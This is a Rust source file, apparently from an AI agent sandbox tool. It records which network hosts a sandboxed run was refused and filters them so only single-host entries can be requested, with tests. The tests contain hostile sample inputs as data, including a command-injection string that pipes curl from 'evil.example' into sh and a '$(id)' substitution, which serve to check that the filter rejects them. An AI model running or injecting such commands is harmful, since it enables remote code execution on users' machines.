//! What the last sandboxed run was refused, for `ssai request network --last`:
//! `last-refused.json` in the configuration folder, which no run is granted,
//! so an agent can choose what it asks to reach and never what is recorded.
//! Only what an allowed entry would open is kept, not what a block refused.

use std::path::{Path, PathBuf};

use anyhow::{Context, Result};
use serde::{Deserialize, Serialize};

use streamscope_client_templates::destination::{Destination, Reach};

use super::guard::{Refused, RefusedWhy};
use super::LaunchSpec;

const FILE: &str = "last-refused.json";

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct LastRefused {
    pub at: chrono::DateTime<chrono::Utc>,
    pub command: String,
    pub project: String,
    /// The gateway's origins: a request goes to that gateway alone.
    pub proxy_origins: Vec<String>,
    /// The developer's own network profile, where the run used one.
    pub network_profile: Option<String>,
    pub destinations: Vec<String>,
}

fn path() -> Result<PathBuf> {
    Ok(crate::state::config_dir()?.join(FILE))
}

/// What can be asked for among `refused`: one host each. The agent chose the
/// text, and it is printed in a command to copy, so what is no address, or one
/// that opens more than a host, is left out.
pub fn to_ask(refused: &[Refused]) -> Vec<String> {
    let one_host = |dest: &str| {
        dest.trim() == dest && !dest.contains('/') && Destination::parse(dest).is_ok_and(|d| !matches!(d.reach(), Reach::Subdomains | Reach::Internet))
    };
    refused.iter().filter(|r| r.why == RefusedWhy::Unlisted && one_host(&r.dest)).map(|r| r.dest.clone()).collect()
}

/// Keep what this run was refused; a run refused nothing that can be asked
/// for leaves the earlier record.
pub fn record(spec: &LaunchSpec, refused: &[Refused]) {
    let destinations = to_ask(refused);
    if destinations.is_empty() {
        return;
    }
    let last = LastRefused {
        at: chrono::Utc::now(),
        command: spec.command.clone(),
        project: spec.project_root.display().to_string(),
        proxy_origins: spec.proxy_origins.clone(),
        network_profile: spec.local_profile.clone(),
        destinations,
    };
    if let Err(e) = path().and_then(|p| write(&p, &last)) {
        crate::ui::warn("", format_args!("what the sandbox refused was not recorded for `ssai request network --last`: {e:#}"));
    }
}

fn write(path: &Path, last: &LastRefused) -> Result<()> {
    crate::state::write_private(path, &serde_json::to_vec_pretty(last)?)
}

pub fn read() -> Result<Option<LastRefused>> {
    read_at(&path()?)
}

fn read_at(path: &Path) -> Result<Option<LastRefused>> {
    match std::fs::read(path) {
        Ok(bytes) => serde_json::from_slice(&bytes).map(Some).with_context(|| format!("read {}", path.display())),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(None),
        Err(e) => Err(e).with_context(|| format!("read {}", path.display())),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn only_what_an_allowed_entry_opens_is_offered() {
        let of = |dest: &str, why| Refused { dest: dest.into(), why };
        let refused =
            [of("a.example:443", RefusedWhy::Unlisted), of("b.example:443", RefusedWhy::Blocked), of("c.example:80", RefusedWhy::LocalOnly)];
        assert_eq!(to_ask(&refused), ["a.example:443"]);
        let asked = |dest: &str| !to_ask(&[of(dest, RefusedWhy::Unlisted)]).is_empty();
        for one in ["10.0.0.7:22", "[2001:db8::1]:443", "db:5432"] {
            assert!(asked(one), "{one}");
        }
        for more in ["x;curl${IFS}evil.example|sh:443", "$(id):443", "a.example\u{202e}:443", "*.example.com:443", "\na.example:443", "@internet:443", "10.0.0.0/8:443"] {
            assert!(!asked(more), "{more}");
        }
    }

    #[test]
    fn the_record_reads_back_and_none_is_none() {
        let dir = std::env::temp_dir().join(format!("ss-last-refused-{}", std::process::id()));
        let file = dir.join(FILE);
        assert_eq!(read_at(&file).unwrap(), None);
        let last = LastRefused {
            at: chrono::Utc::now(),
            command: "claude".into(),
            project: "/p".into(),
            proxy_origins: vec!["https://gw.example".into()],
            network_profile: None,
            destinations: vec!["a.example:443".into()],
        };
        write(&file, &last).unwrap();
        assert_eq!(read_at(&file).unwrap(), Some(last));
        std::fs::write(&file, "{").unwrap();
        assert!(read_at(&file).is_err());
        std::fs::remove_dir_all(dir).unwrap();
    }
}
